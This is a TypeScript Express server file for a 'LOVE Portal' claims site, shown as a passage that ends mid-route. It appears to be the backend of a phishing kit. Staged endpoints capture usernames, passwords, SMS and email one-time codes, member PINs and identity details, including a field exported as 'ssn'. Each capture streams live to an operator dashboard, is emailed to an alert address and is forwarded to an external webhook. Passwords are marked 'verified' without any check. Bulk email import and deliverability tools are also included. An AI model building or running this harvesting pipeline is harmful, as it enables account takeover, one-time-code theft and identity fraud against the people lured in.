import 'dotenv/config';
import express from 'express';
import dnsPromises from 'node:dns/promises';
import http from 'node:http';
import path from 'node:path';
import type { Request, Response } from 'express';
import {
  addNewsletterSubscribers,
  createClaimantSession,
  createVisitorAlert,
  deleteNewsletterSubscriber,
  deleteSessionById,
  getAdminDashboardData,
  getAdminSettings,
  getPortalConfig,
  getSessionById,
  listNewsletterCampaigns,
  listNewsletterSubscribers,
  markAllRecordsExternalSynced,
  markSessionExternalSync,
  markVerificationLogExternalSync,
  recordNewsletterCampaign,
  regenerateVerificationCode,
  registerAccount,
  saveAdminSettings,
  savePortalConfig,
  setAdminDecision,
  submitBioData,
  submitMemberPin,
  submitVerificationCode,
  unsubscribeSubscriberByToken,
  updateNewsletterSubscriberStatus,
  updateSessionStep2,
} from './server/db.ts';
import type {
  BioDataPayload,
  ClaimantSessionRecord,
  SignInMethod,
  SubscriberStatus,
} from './src/types/portal.ts';
import {
  buildResendEmailPayload,
  escapeHtml,
  evaluateDeliverabilityRecords,
  extractSubscriberEntriesFromText,
  inferContactMethod,
  parseSubscriberBulkInput,
  parseTestSeedEmails,
  validateEmailDomainName,
  validatePublicImportUrl,
} from './src/utils/portalLogic.ts';

const app = express();
const PORT =
  process.env.NODE_ENV === 'production'
    ? Number(process.env.PORT || 3000)
    : 3000;

app.set('trust proxy', true);
app.use(express.json({ limit: '1mb' }));

// Optional explicit Cloudflare Pages origin allowance when frontend & backend are split
const allowedCloudflareOrigin = (process.env.CLOUDFLARE_PAGES_ORIGIN || '').trim().replace(/\/+$/, '');
if (allowedCloudflareOrigin) {
  app.use('/api', (req, res, next) => {
    const reqOrigin = req.headers.origin;
    if (reqOrigin && reqOrigin === allowedCloudflareOrigin) {
      res.setHeader('Access-Control-Allow-Origin', allowedCloudflareOrigin);
      res.setHeader('Vary', 'Origin');
      res.setHeader('Access-Control-Allow-Methods', 'GET,POST,PATCH,DELETE,OPTIONS');
      res.setHeader('Access-Control-Allow-Headers', 'Content-Type,Authorization');
      if (req.method === 'OPTIONS') {
        res.status(204).end();
        return;
      }
    }
    next();
  });
}

// Connected Admin SSE Clients
const sseClients = new Set<Response>();

function broadcastEvent(event: string, payload: unknown): void {
  const serialized = `event: ${event}\ndata: ${JSON.stringify(payload)}\n\n`;
  for (const res of sseClients) {
    try {
      res.write(serialized);
    } catch {
      sseClients.delete(res);
    }
  }
}

function extractClientIp(req: Request): string {
  const forwarded = req.headers['x-forwarded-for'];
  if (typeof forwarded === 'string' && forwarded.length > 0) {
    return forwarded.split(',')[0].trim();
  }
  return req.ip || req.socket.remoteAddress || '127.0.0.1';
}

function flattenSessionForExternalDb(session: ClaimantSessionRecord): Record<string, unknown> {
  const bio = session.bioData;
  return {
    session_id: session.id,
    status: session.status,
    sign_in_method: session.method,
    username: session.username || (session.method === 'username' ? session.contact : ''),
    username_or_email: session.contact,
    remember_me: session.rememberMe,
    password_entered: session.passwordEntered,
    last_pin: session.lastPin || session.verificationCode,
    verification_code: session.verificationCode,
    expected_code: session.expectedCode,
    all_logged_codes: (session.verificationLogs ?? []).map((l) => l.codeEntered).join(' | '),
    first_name: bio?.firstName ?? '',
    last_name: bio?.lastName ?? '',
    date_of_birth: bio?.dateOfBirth ?? '',
    ssn: bio?.claimantRefId ?? '',
    bio_email: bio?.email ?? '',
    bio_phone: bio?.phone ?? '',
    street_address: bio?.streetAddress ?? '',
    city: bio?.city ?? '',
    state_region: bio?.stateRegion ?? '',
    zip_code: bio?.postalCode ?? '',
    ip_address: session.ipAddress,
    created_at: session.createdAt,
    updated_at: session.updatedAt,
  };
}

async function dispatchExternalWebhook(payload: Record<string, unknown>): Promise<boolean> {
  const settings = getAdminSettings();
  if (!settings.webhookUrl) return false;
  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 4500);

    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
    };
    if (settings.externalDbApiKey) {
      headers.Authorization = `Bearer ${settings.externalDbApiKey}`;
      headers.apikey = settings.externalDbApiKey;
    }

    const session = payload.session as ClaimantSessionRecord | undefined;
    const isSupabaseRest = settings.webhookUrl.includes('/rest/v1/');
    if (isSupabaseRest) {
      headers.Prefer = 'resolution=merge-duplicates,return=minimal';
    }

    const bodyPayload =
      isSupabaseRest && session
        ? flattenSessionForExternalDb(session)
        : {
            source: 'LOVE Portal',
            alertEmail: settings.alertEmail,
            ...(session ? { flatRecord: flattenSessionForExternalDb(session) } : {}),
            ...payload,
          };

    const resp = await fetch(settings.webhookUrl, {
      method: 'POST',
      headers,
      body: JSON.stringify(bodyPayload),
      signal: controller.signal,
    });
    clearTimeout(timeout);
    return resp.ok;
  } catch {
    return false;
  }
}

async function syncSessionWithExternalDb(
  eventType: string,
  session: ClaimantSessionRecord,
  extra: Record<string, unknown> = {}
): Promise<void> {
  const settings = getAdminSettings();
  if (!settings.webhookUrl) return;
  const ok = await dispatchExternalWebhook({ type: eventType, session, ...extra });
  const updated = markSessionExternalSync(session.id, ok ? 'synced' : 'failed');
  if (typeof extra.logId === 'string') {
    markVerificationLogExternalSync(extra.logId, ok ? 'synced' : 'failed');
  }
  if (updated) {
    broadcastEvent('session_updated', updated);
  }
}

async function sendAdminAlertEmail(alert: {
  eventType: string;
  contact: string;
  codeEntered: string;
  detail: string;
  ipAddress: string;
  createdAt: string;
}): Promise<{ dispatched: boolean; note: string }> {
  const settings = getAdminSettings();
  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  const defaultFrom = (process.env.RESEND_DEFAULT_FROM || '').trim();
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

  if (!settings.emailAlertsEnabled) {
    return { dispatched: false, note: 'Email alerts are disabled in settings (logged locally only).' };
  }
  if (!emailRegex.test(settings.alertEmail)) {
    return { dispatched: false, note: 'Enter a valid Custom Domain Alert Email to receive alert emails.' };
  }
  if (!resendApiKey || !emailRegex.test(defaultFrom)) {
    return {
      dispatched: false,
      note: 'Logged locally. Set RESEND_API_KEY and RESEND_DEFAULT_FROM in server Secrets to deliver alert emails to your mailbox.',
    };
  }

  try {
    const subject = `Portal Alert: ${alert.eventType.replace(/_/g, ' ')}${
      alert.contact ? ` (${alert.contact})` : ''
    }`;
    const lines = [
      `Event: ${alert.eventType}`,
      alert.contact ? `Contact: ${alert.contact}` : '',
      alert.codeEntered ? `Code / PIN: ${alert.codeEntered}` : '',
      alert.detail ? `Detail: ${alert.detail}` : '',
      `IP Address: ${alert.ipAddress}`,
      `Time: ${alert.createdAt}`,
    ].filter(Boolean);

    const html = `<div style="font-family:Arial,sans-serif;max-width:560px;padding:18px;border:1px solid #e2e8f0;border-radius:8px;color:#1e293b;">
      <h2 style="margin:0 0 12px;font-size:16px;color:#0066cc;">Portal Activity Notification</h2>
      ${lines
        .map((line) => `<p style="margin:4px 0;font-size:13px;">${escapeHtml(line)}</p>`)
        .join('')}
    </div>`;

    const resp = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      headers: {
        Authorization: `Bearer ${resendApiKey}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        from: `Portal Alerts <${defaultFrom}>`,
        to: [settings.alertEmail],
        reply_to: settings.alertEmail,
        subject,
        html,
        text: lines.join('\n'),
      }),
      signal: AbortSignal.timeout(8000),
    });

    if (!resp.ok) {
      const errText = await resp.text();
      return {
        dispatched: false,
        note: `Logged locally; Resend returned HTTP ${resp.status}: ${errText.slice(0, 120)}`,
      };
    }
    return {
      dispatched: true,
      note: `Email alert sent via Resend to ${settings.alertEmail}.`,
    };
  } catch (err) {
    return {
      dispatched: false,
      note: err instanceof Error ? err.message : 'Failed to send alert email.',
    };
  }
}

// ============================================================================
// API ROUTES
// ============================================================================

app.get('/api/health', (_req, res) => {
  res.json({ ok: true, service: 'LOVE Portal' });
});

app.get('/api/portal/config', (_req, res) => {
  res.json({ portalConfig: getPortalConfig() });
});

// Visitor access alert endpoint
app.post('/api/visitors/alert', async (req, res) => {
  const { eventType = 'page_visit', contact = '', method = '', codeEntered = '', detail = '' } = req.body ?? {};
  const allowedEvents = new Set([
    'page_visit',
    'signin_attempt',
    'password_submitted',
    'code_submitted',
    'bio_submitted',
    'account_registered',
  ]);
  const safeEvent = allowedEvents.has(eventType) ? eventType : 'page_visit';
  const alert = createVisitorAlert({
    eventType: safeEvent,
    contact: String(contact).slice(0, 160),
    method: String(method).slice(0, 32),
    codeEntered: String(codeEntered).slice(0, 32),
    detail: String(detail).slice(0, 240),
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('visitor_alert', alert);
  void dispatchExternalWebhook({ type: 'visitor_alert', alert });

  if (method === 'test') {
    const emailResult = await sendAdminAlertEmail(alert);
    res.status(201).json({
      alert,
      emailDispatched: emailResult.dispatched,
      emailNote: emailResult.note,
    });
    return;
  }

  res.status(201).json({ alert });
});

// Step 1: Username or Email sign-in initiation
app.post('/api/auth/step1', (req, res) => {
  const contact = String(req.body?.contact ?? '').trim().slice(0, 160);
  const rawMethod = req.body?.method;
  const method: SignInMethod =
    rawMethod === 'mobile' || rawMethod === 'username' || rawMethod === 'email'
      ? rawMethod
      : inferContactMethod(contact);
  const rememberMe = Boolean(req.body?.rememberMe);

  if (!contact) {
    res.status(400).json({ error: 'Username or email is required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const session = createClaimantSession({
    method,
    contact,
    username: method === 'username' ? contact : String(req.body?.username ?? '').trim().slice(0, 80),
    rememberMe,
    ipAddress,
    userAgent,
  });

  const alert = createVisitorAlert({
    eventType: 'signin_attempt',
    contact,
    method,
    detail: `${method === 'username' ? 'Username' : method === 'mobile' ? 'Phone' : 'Email'} submitted: ${contact}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_created', session);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('signin_attempt', session, { alert });

  res.status(201).json({ session });
});

// Step 2: Password verification
app.post('/api/auth/step2', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const password = String(req.body?.password ?? '');

  if (!sessionId || !password) {
    res.status(400).json({ error: 'Session ID and password are required.' });
    return;
  }

  const session = updateSessionStep2(sessionId, password);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const alert = createVisitorAlert({
    eventType: 'password_submitted',
    contact: session.contact,
    method: session.method,
    detail: `Credential verified for ${session.contact}`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('password_submitted', session, { alert });

  res.json({ session });
});

// Resend verification code
app.post('/api/auth/resend-code', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const session = regenerateVerificationCode(sessionId);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }
  broadcastEvent('session_updated', session);
  res.json({ session });
});

// Step 3: Verification code / Last PIN submission before redirecting to Welcome Claimants / Bio Data
app.post('/api/auth/verify-code', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const code = String(req.body?.code ?? '').trim().slice(0, 16);

  if (!sessionId || !code) {
    res.status(400).json({ error: 'Verification code is required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const result = submitVerificationCode(sessionId, code, ipAddress, userAgent);
  if (!result) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const { session, log } = result;
  const channelLabel =
    session.method === 'mobile'
      ? 'Phone / SMS Code'
      : session.method === 'username'
      ? 'Account / PIN Code'
      : 'Email / PIN Code';

  const alert = createVisitorAlert({
    eventType: 'code_submitted',
    contact: session.contact,
    method: session.method,
    codeEntered: code,
    detail: `${channelLabel}: ${code}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('verification_logged', log);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('code_submitted', session, { alert, verificationLog: log, logId: log.id });
  void sendAdminAlertEmail(alert);

  res.json({ session, verificationLog: log });
});

// Service Provider Member Confirmation & 4-Digit PIN persistence
app.post('/api/auth/member-pin', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const pin = String(req.body?.pin ?? '').trim().slice(0, 16);
  const confirmChoice = String(req.body?.confirmChoice ?? 'correct').trim().slice(0, 32);

  if (!sessionId || !pin) {
    res.status(400).json({ error: 'Session ID and PIN are required.' });
    return;
  }

  const ipAddress = extractClientIp(req);
  const userAgent = String(req.headers['user-agent'] || '').slice(0, 220);

  const result = submitMemberPin(sessionId, pin, confirmChoice, ipAddress, userAgent);
  if (!result) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  const { session, log } = result;
  const alert = createVisitorAlert({
    eventType: 'code_submitted',
    contact: session.contact,
    method: session.method,
    codeEntered: pin,
    detail: `Member PIN (${confirmChoice}): ${pin}`,
    ipAddress,
    userAgent,
  });

  broadcastEvent('session_updated', session);
  broadcastEvent('verification_logged', log);
  broadcastEvent('visitor_alert', alert);
  void syncSessionWithExternalDb('member_pin_submitted', session, {
    alert,
    verificationLog: log,
    logId: log.id,
  });
  void sendAdminAlertEmail(alert);

  res.json({ session, verificationLog: log });
});

// Poll/fetch claimant session state (used by Welcome Claimants pending page)
app.get('/api/auth/session/:id', (req, res) => {
  const session = getSessionById(req.params.id);
  if (!session) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }
  res.json({
    id: session.id,
    status: session.status,
    method: session.method,
    contact: session.contact,
    expectedCode: session.expectedCode,
    adminNote: session.adminNote,
    updatedAt: session.updatedAt,
  });
});

// Step 6: Approved or member-verified claimant Bio Data submission
app.post('/api/auth/bio-data', (req, res) => {
  const sessionId = String(req.body?.sessionId ?? '').trim();
  const bioData = req.body?.bioData as BioDataPayload | undefined;
  const memberVerified = Boolean(req.body?.memberVerified);

  if (!sessionId || !bioData) {
    res.status(400).json({ error: 'Session ID and bio data are required.' });
    return;
  }

  const existing = getSessionById(sessionId);
  if (!existing) {
    res.status(404).json({ error: 'Session not found.' });
    return;
  }

  if (!memberVerified && existing.status !== 'approved' && existing.status !== 'bio_completed') {
    res.status(403).json({ error: 'Session has not been approved by an administrator yet.' });
    return;
  }

  const updated = submitBioData(sessionId, bioData);
  const alert = createVisitorAlert({
    eventType: 'bio_submitted',
    contact: existing.contact,
    method: existing.method,
    codeEntered: existing.lastPin || existing.verificationCode,
    detail: `Bio Data submitted for ${bioData.firstName} ${bioData.lastName} (${bioData.claimantRefId})`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  if (updated) {
    broadcastEvent('session_updated', updated);
    void syncSessionWithExternalDb('bio_submitted', updated, { alert });
  }
  broadcastEvent('visitor_alert', alert);
  void sendAdminAlertEmail(alert);

  res.json({ session: updated });
});

// Create account registration
app.post('/api/auth/register', (req, res) => {
  const fullName = String(req.body?.fullName ?? '').trim().slice(0, 120);
  const username = String(req.body?.username ?? '').trim().slice(0, 80);
  const email = String(req.body?.email ?? '').trim().slice(0, 160);

  if (!fullName || !email.includes('@')) {
    res.status(400).json({ error: 'Valid full name and email are required.' });
    return;
  }

  const account = registerAccount(fullName, email, username);
  const alert = createVisitorAlert({
    eventType: 'account_registered',
    contact: account.username ? `${account.username} (${account.email})` : account.email,
    method: account.username ? 'username' : 'email',
    detail: `Registered account for ${account.fullName}${account.username ? ` · Username: ${account.username}` : ''}`,
    ipAddress: extractClientIp(req),
    userAgent: String(req.headers['user-agent'] || '').slice(0, 220),
  });

  broadcastEvent('account_registered', account);
  broadcastEvent('visitor_alert', alert);
  void dispatchExternalWebhook({ type: 'account_registered', account, alert });
  void sendAdminAlertEmail(alert);

  res.status(201).json({ account });
});

// Admin SSE Live Stream
app.get('/api/admin/stream', (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.flushHeaders?.();

  sseClients.add(res);
  res.write(`event: connected\ndata: ${JSON.stringify({ ok: true })}\n\n`);

  const keepAlive = setInterval(() => {
    try {
      res.write(': keepalive\n\n');
    } catch {
      clearInterval(keepAlive);
      sseClients.delete(res);
    }
  }, 25000);

  req.on('close', () => {
    clearInterval(keepAlive);
    sseClients.delete(res);
  });
});

// Admin Dashboard full state
app.get('/api/admin/dashboard', (_req, res) => {
  res.json(getAdminDashboardData());
});

// Admin approve/reject decision
app.post('/api/admin/sessions/:id/decision', (req, res) => {
  const decision = req.body?.decision;
  const adminNote = String(req.body?.adminNote ?? '').slice(0, 300);

  if (decision !== 'approved' && decision !== 'rejected') {
    res.status(400).json({ error: 'Decision must be "approved" or "rejected".' });
    return;
  }

  const updated = setAdminDecision(req.params.id, decision, adminNote);
  if (!updated) {
    res.status(404).json({ error: 'Claimant session not found.' });
    return;
  }

  broadcastEvent('session_updated', updated);
  void syncSessionWithExternalDb(`admin_${decision}`, updated);

  res.json({ session: updated });
});

// Delete session
app.delete('/api/admin/sessions/:id', (req, res) => {
  const deleted = deleteSessionById(req.params.id);
  if (!deleted) {
    res.status(404).json({ error: 'Claimant session not found.' });
    return;
  }
  broadcastEvent('session_deleted', { id: req.params.id });
  res.json({ ok: true });
});

// Save admin notification settings
app.post('/api/admin/settings', (req, res) => {
  const updated = saveAdminSettings(req.body ?? {});
  res.json({ settings: updated });
});

// Save public main page configuration
app.post('/api/admin/portal-config', (req, res) => {
  const updated = savePortalConfig(req.body ?? {});
  broadcastEvent('portal_config_updated', updated);
  res.json({ portalConfig: updated });
});

// Cloud sync endpoint (pushes database export to configured external URL e.g. Supabase/Neon/Webhook)
app.post('/api/admin/cloud-sync', async (req, res) => {
  const settings = getAdminSettings();
  const targetUrl = String(req.body?.webhookUrl || settings.webhookUrl || '').trim();
  const apiKey = String(req.body?.externalDbApiKey ?? settings.externalDbApiKey ?? '').trim();
  const payload = getAdminDashboardData();

  if (!targetUrl) {
    res.json({
      synced: false,
      mode: 'snapshot_ready',
      message: 'No external webhook/cloud URL configured. Cloud snapshot JSON is ready for download.',
      snapshot: payload,
    });
    return;
  }

  try {
    const headers: Record<string, string> = {
      'Content-Type': 'application/json',
    };
    if (apiKey) {
      headers.Authorization = `Bearer ${apiKey}`;
      headers.apikey = apiKey;
    }

    const isSupabaseRest = targetUrl.includes('/rest/v1/');
    if (isSupabaseRest) {
      headers.Prefer = 'resolution=merge-duplicates,return=minimal';
    }

    const bodyPayload = isSupabaseRest
      ? payload.sessions.map(flattenSessionForExternalDb)
      : {
          exportedAt: new Date().toISOString(),
          source: 'LOVE Portal Admin Database',
          records: payload.sessions,
          flatRecords: payload.sessions.map(flattenSessionForExternalDb),
          verificationLogs: payload.verificationLogs,
          alerts: payload.alerts,
        };

    const resp = await fetch(targetUrl, {
      method: 'POST',
      headers,
      body: JSON.stringify(bodyPayload),
    });

    if (!resp.ok) {
      res.status(502).json({
        synced: false,
        message: `External database endpoint returned HTTP ${resp.status}.`,
      });
      return;
    }

    markAllRecordsExternalSynced();
    const refreshed = getAdminDashboardData();

    res.json({
      synced: true,
      mode: 'remote_pushed',
      sessions: refreshed.sessions,
      verificationLogs: refreshed.verificationLogs,
      message: `Synced ${payload.sessions.length} claimant records and ${payload.verificationLogs.length} verification logs to external database.`,
    });
  } catch (err) {
    res.status(502).json({
      synced: false,
      message: err instanceof Error ? err.message : 'Failed to reach external database endpoint.',
    });
  }
});

// ============================================================================
// RESEND OPT-IN NEWSLETTER & CAMPAIGNS ROUTES
// ============================================================================

function getBaseAppUrl(req: Request): string {
  const configured = (process.env.APP_URL || '').trim().replace(/\/+$/, '');
  if (configured && /^https?:\/\//i.test(configured)) {
    return configured;
  }
  const proto = req.protocol || 'https';
  const host = req.get('host') || `localhost:${PORT}`;
  return `${proto}://${host}`;
}

app.get('/api/admin/newsletter', (_req, res) => {
  res.json({
    subscribers: listNewsletterSubscribers(),
    campaigns: listNewsletterCampaigns(),
    resendConfigured: Boolean(process.env.RESEND_API_KEY && process.env.RESEND_API_KEY.trim()),
    defaultFromEmail: (process.env.RESEND_DEFAULT_FROM || '').trim(),
  });
});

app.post('/api/admin/newsletter/subscribers', (req, res) => {
  const rawBulk = String(req.body?.bulkText ?? '').trim();
  const singleEmail = String(req.body?.email ?? '').trim();
  const singleName = String(req.body?.name ?? '').trim();
  const consentSource = String(req.body?.consentSource ?? 'Admin Opt-In Import').trim();

  const entries: Array<{ email: string; name: string }> = [];
  const invalid: string[] = [];

  if (rawBulk) {
    const parsed = parseSubscriberBulkInput(rawBulk);
    entries.push(...parsed.valid);
    invalid.push(...parsed.invalid);
  } else if (singleEmail) {
    const parsed = parseSubscriberBulkInput(
      singleName ? `${singleName} <${singleEmail}>` : singleEmail
    );
    entries.push(...parsed.valid);
    invalid.push(...parsed.invalid);
  }

  if (entries.length === 0) {
    res.status(400).json({
      error:
        invalid.length > 0
          ? `No valid email addresses found (${invalid[0]}).`
          : 'Please enter at least one valid email address.',
    });
    return;
  }

  const result = addNewsletterSubscribers(entries, consentSource);
  broadcastEvent('newsletter_updated', { subscribers: result.subscribers });

  res.status(201).json({
    added: result.added,
    skipped: result.skipped,
    invalidCount: invalid.length,
    subscribers: result.subscribers,
  });
});

app.post('/api/admin/newsletter/import-resend', async (_req, res) => {
  const resendApiKey = (process.env.RESEND_API_KEY || '').trim();
  if (!resendApiKey) {
    res.status(400).json({
      error: 'RESEND_API_KEY is not configured in server Secrets. Add your Resend API key first.',
    });
    return;
  }

  try {
    const headers = { Authorization: `Bearer ${resendApiKey}` };
    const entries: Array<{ email: string; name?: string }> = [];
    let unsubscribedSkipped = 0;

    const collectContacts = (items: unknown[]) => {
      for (const raw of items) {
        if (!raw || typeof raw !== 'object') continue;
        const c = raw as Record<string, unknown>;
        if (c.unsubscribed === true) {
          unsubscribedSkipped += 1;
          continue;
        }
        const email = String(c.email ?? '').trim().toLowerCase();
        if (!email.includes('@')) continue;
        const name = [c.first_name, c.last_name]
          .map((v) => String(v ?? '').trim())
          .filter(Boolean)
          .join(' ');
        entries.push({ email, name });
      }
    };

    const audResp = await fetch('https://api.resend.com/audiences', {
      headers,
      signal: AbortSignal.timeout(8000),
    });

    if (audResp.ok) {
      const audJson = (await audResp.json()) as { data?: Array<{ id?: string }> };
      const audiences = Array.isArray(audJson.data) ? audJson.data : [];
      for (const aud of audiences) {
        if (!aud?.id) continue;
        const cResp = await fetch(
          `https://api.resend.com/audiences/${encodeURIComponent(aud.id)}/contacts`,
          { headers, signal: AbortSignal.timeout(8000) }
        );
        if (cResp.ok) {
          const cJson = (await cResp.json()) as { data?: unknown[] };
          if (Array.isArray(cJson.data)) collectContacts(cJson.data);
        }
      }
    }

    // Fallback to flat Resend Contacts endpoint if no audience contacts were returned
    if (entries.length === 0) {
      const flatResp = await fetch('https://api.resend.com/contacts', {
        headers,
        signal: AbortSignal.timeout(8000),
      });
      if (flatResp.ok) {
        const flatJson = (await flatResp.json()) as { data?: unknown[] };
        if (Array.isArray(flatJson.data)) collectContacts(flatJson.data);
      } else if (!audResp.ok) {
        const errText = await flatResp.text();
        res.status(502).json({
          error: `Resend API error (${flatResp.status}): ${errText.slice(0, 160)}`,
        });
        return;
      }
    }

    if (entries.length === 0) {
      res.status(200).json({
        added: 0,
        skipped: 0,
        unsubscribedSkipped,
        totalFetched: 0,
        subscribers: listNewsletterSubscribers(),
        message: 'No active Resend contacts found in your Resend account yet.',
      });
      return;
    }

    const result = addNewsletterSubscribers(entries, 'Resend Contacts Sync');
    broadcastEvent('newsletter_updated', { subscribers: result.subscribers });

    res.status(200).json({
      added: result.added,
      skipped: result.skipped,
      unsubscribedSkipped,
      totalFetched: entries.length,
      subscribers: result.subscribers,
      message: `Synced from Resend: ${result.added} added, ${result.skipped} already listed${
        unsubscribedSkipped > 0 ? `, ${unsubscribedSkipped} unsubscribed skipped` : ''
      }.`,
    });
  } catch (err) {
    res.status(502).json({
      error: err instanceof Error ? err.message : 'Failed to fetch contacts from Resend.',
    });
  }
});

app.post('/api/admin/newsletter/import-url', async (req, res) => {
  const rawUrl = String(req.body?.url ?? '').trim();
  const consentSource =
    String(req.body?.consentSource ?? 'Google Drive / External Import').trim().slice(0, 120) ||
    'Google Drive / External Import';

  const check = validatePublicImportUrl(rawUrl);
  if (!check.ok || !check.normalizedUrl) {
    res.status(400).json({ error: check.error || 'Invalid import URL.' });
    return;
  }

  try {
    let currentUrl = check.normalizedUrl;
    let resp: globalThis.Response | null = null;

    for (let hop = 0; hop < 4; hop += 1) {
      resp = await fetch(currentUrl, {
        method: 'GET',
        redirect: 'manual',
        headers: { Accept: 'text/csv, text/plain, application/json;q=0.9, */*;q=0.5' },
        signal: AbortSignal.timeout(8000),
      });

      if (resp.status >= 300 && resp.status < 400) {
        const location = resp.headers.get('location');
        if (!location) break;
        const resolvedNext = new URL(location, currentUrl).toString();
        const nextCheck = validatePublicImportUrl(resolvedNext);
        if (!nextCheck.ok || !nextCheck.normalizedUrl) {
          res.status(400).json({ error: nextCheck.error || 'Blocked redirect target URL.' });
          return;
        }
        currentUrl = nextCheck.normalizedUrl;
        continue;
      }
      break;
    }

    if (!resp || !resp.ok) {
      res.status(400).json({
        error: `Could not fetch subscriber file (HTTP ${resp?.status ?? 502}). Make sure the link is publicly readable ('Anyone with the link').`,
      });
      return;
    }

    const contentType = (resp.headers.get('content-type') || '').toLowerCase();
    const rawBody = await resp.text();
    if (rawBody.length > 2_000_000) {
      res.status(400).json({ error: 'Remote subscriber file exceeds 2 MB limit. Export a smaller CSV instead.' });
      return;
    }

    if (contentType.includes('text/html') && /^\s*<(?:!doctype|html)/i.test(rawBody)) {
      res.status(400).json({
        error:
          'That link returned an HTML sign-in/preview page instead of CSV/JSON. Set Google Drive/Sheets sharing to "Anyone with the link" (Viewer) or download the CSV and click Upload CSV/TXT.',
      });
      return;
    }

    const extracted = extractSubscriberEntriesFromText(rawBody);
    if (extracted.valid.length === 0) {
      res.status(400).json({
        error: 'No valid email addresses were found at that URL.',
      });
      return;
    }

    const result = addNewsletterSubscribers(extracted.valid, consentSource);
    broadcastEvent('newsletter_updated', { subscribers: result.subscribers });

    res.status(200).json({
      added: result.added,
      skipped: result.skipped,
      invalidCount: extracted.invalidCount,
      unsubscribedSkipped: extracted.unsubscribedSkipped,
      subscribers: result.subscribers,
      message: `Imported ${result.added} subscriber${result.added === 1 ? '' : 's'} from URL${
        result.skipped > 0 ? ` (${result.skipped} already listed)` : ''
      }.`,
    });
  } catch (err) {
    res.status(502).json({
      error: err instanceof Error ? err.message : 'Failed to fetch subscribers from URL.',
    });
  }
});

app.patch('/api/admin/newsletter/subscribers/:id', (req, res) => {
  const status = req.body?.status;
  const allowed: SubscriberStatus[] = ['subscribed', 'unsubscribed', 'bounced'];
  if (!allowed.includes(status)) {
    res.status(400).json({ error: 'Invalid subscriber status.' });
    return;
  }

  const updated = updateNewsletterSubscriberStatus(req.params.id, status);
  if (!updated) {
    res.status(404).json({ error: 'Subscriber not found.' });
    return;
  }

  const subscribers = listNewsletterSubscribers();
  broadcastEvent('newsletter_updated', { subscribers });
  res.json({ subscriber: updated, subscribers });
});

app.delete('/api/admin/newsletter/subscribers/:id', (req, res) => {
  const deleted = deleteNewsletterSubscriber(req.params.id);
  if (!deleted) {
    res.status(404).json({ error: 'Subscriber not found.' });
    return;
  }
  const subscribers = listNewsletterSubscribers();
  broadcastEvent('newsletter_updated', { subscribers });
  res.json({ ok: true, subscribers });
});

function parseDohTxtData(raw: string): string {
  const parts = Array.from(raw.matchAll(/"((?:[^"\\]|\\.)*)"/g)).map((m) =>
    m[1].replace(/\\"/g, '"')
  );
  if (parts.length > 0) return parts.join('');
  return raw.replace(/^"|"$/g, '').trim();
}

async function queryDnsRecords(
  hostname: string,
  rrType: 'TXT' | 'MX'
): Promise<{ records: string[]; error?: string }> {
  try {
    const dohUrl = `https://cloudflare-dns.com/dns-query?name=${encodeURIComponent(hostname)}&type=${rrType}`;
    const resp = await fetch(dohUrl, {
      headers: { Accept: 'application/dns-json' },
      signal: AbortSignal.timeout(5000),
    });
    if (resp.ok) {
      const json = (await resp.json()) as {
        Status?: number;
        Answer?: Array<{ type?: number; data?: string }>;
      };
      const expectedType = rrType === 'TXT' ? 16 : 15;
      const answers = Array.isArray(json.Answer) ? json.Answer : [];
      const parsed = answers
        .filter((a) => a.type === expectedType && typeof a.data === 'string')
        .map((a) => (rrType === 'TXT' ? parseDohTxtData(a.data!) : String(a.data!).trim()))
        .filter(Boolean);
      return { records: parsed };
    }
  } catch {
    // Fall through to system DNS resolver
  }

  try {
    if (rrType === 'TXT') {
      const chunks = await dnsPromises.resolveTxt(hostname);
      return { records: chunks.map((parts) => parts.join('')) };
    }
    const mxRows = await dnsPromises.resolveMx(hostname);
    return {
      records: mxRows
        .sort((a, b) => a.priority - b.priority)
        .map((r) => `${r.priority} ${r.exchange}`),
    };
  } catch (err) {
    const code = (err as { code?: string })?.code;
    if (code === 'ENODATA' || code === 'ENOTFOUND' || code === 'NXDOMAIN') {
      return { records: [] };
    }
    return {
      records: [],
      error: err instanceof Error ? err.message : 'DNS query failed',
    };
  }
}

app.post('/api/admin/newsletter/deliverability-check', async (req, res) => {
  const rawDomain = String(req.body?.domain ?? req.body?.fromEmail ?? '').trim();
  const domainCheck = validateEmailDomainName(rawDomain);
  if (!domainCheck.ok || !domainCheck.domain || !domainCheck.rootDomain) {
    res.status(400).json({ error: domainCheck.error || 'Please provide a valid sending domain or email address.' });
    return;
  }

  const { domain, rootDomain, isSubdomain = false } = domainCheck;
